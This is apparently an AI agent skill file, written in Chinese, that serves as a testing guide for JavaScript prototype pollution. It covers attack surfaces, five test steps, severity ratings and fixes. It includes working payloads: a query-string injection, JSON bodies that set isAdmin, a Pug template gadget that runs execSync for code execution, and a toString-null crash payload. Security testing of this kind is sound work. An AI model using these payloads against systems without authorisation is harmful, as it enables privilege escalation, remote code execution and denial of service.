---
name: js_prototype_chain_abuse
description: 原型污染测试，涵盖客户端和服务端 JavaScript 对象原型操纵
---

# 原型污染

原型污染允许攻击者向 JavaScript 的 `Object.prototype` 注入属性，影响应用中的所有对象。这可能导致 XSS、RCE、认证绕过或拒绝服务。

## 攻击面

**客户端**
- 解析为对象的 URL 查询参数（例如 `?__proto__[admin]=true`）
- Hash 片段、JSON 合并操作
- 脆弱库：lodash、jQuery（旧版）、Hoek、merge/deepmerge、qs

**服务端（Node.js）**
- JSON 请求体反序列化
- 深度合并/扩展工具
- 评估污染属性的模板引擎

## 测试方法

### 步骤 1 – 客户端检测
在浏览器控制台中，通过 URL 注入：
```
https://target.com/?__proto__[polluted]=yes
```
然后检查：`({}).polluted === "yes"` — 如果为 `true`，则应用存在漏洞。

### 步骤 2 – JSON 请求体注入
```json
{"__proto__": {"isAdmin": true}}
{"constructor": {"prototype": {"isAdmin": true}}}
```
在 POST 请求体中发送；检查后续请求是否获得提升的权限。

### 步骤 3 – Gadget 搜寻（服务端 RCE）
Node.js 中的常见 gadgets：
- `child_process.spawn` 选项被 `shell: true` 污染
- 模板引擎：Handlebars、Pug、EJS 检查污染属性
- `JSON.parse` / `Object.assign` 插槽

```json
{"__proto__": {"outputFunctionName": "_x; process.mainModule.require('child_process').execSync('id > /tmp/pwned'); //"}}
```
（Pug 模板 RCE gadget）

### 步骤 4 – 尝试的属性名
- `__proto__`
- `constructor.prototype`
- `__proto__.constructor.prototype`

### 步骤 5 – 通过污染实现 DoS
```json
{"__proto__": {"toString": null}}
```
覆盖内置方法可能导致 Node.js 进程崩溃。

## 严重程度评估

| 条件 | 严重程度 |
|------|----------|
| 通过 gadget 链实现服务端 RCE | 严重 |
| 认证/授权绕过 | 高 |
| 通过污染插槽实现客户端 XSS | 高 |
| 拒绝服务 | 中 |

## 修复

- 使用 `Object.create(null)` 作为保存用户提供键的字典
- 验证/清理键：拒绝 `__proto__`、`constructor`、`prototype`
- 对用户控制的键值对使用 `Map` 而非普通对象
- 升级脆弱库（lodash ≥ 4.17.21、qs ≥ 6.10.3）
- 在 Node.js 中设置 `--frozen-intrinsics`（实验性）
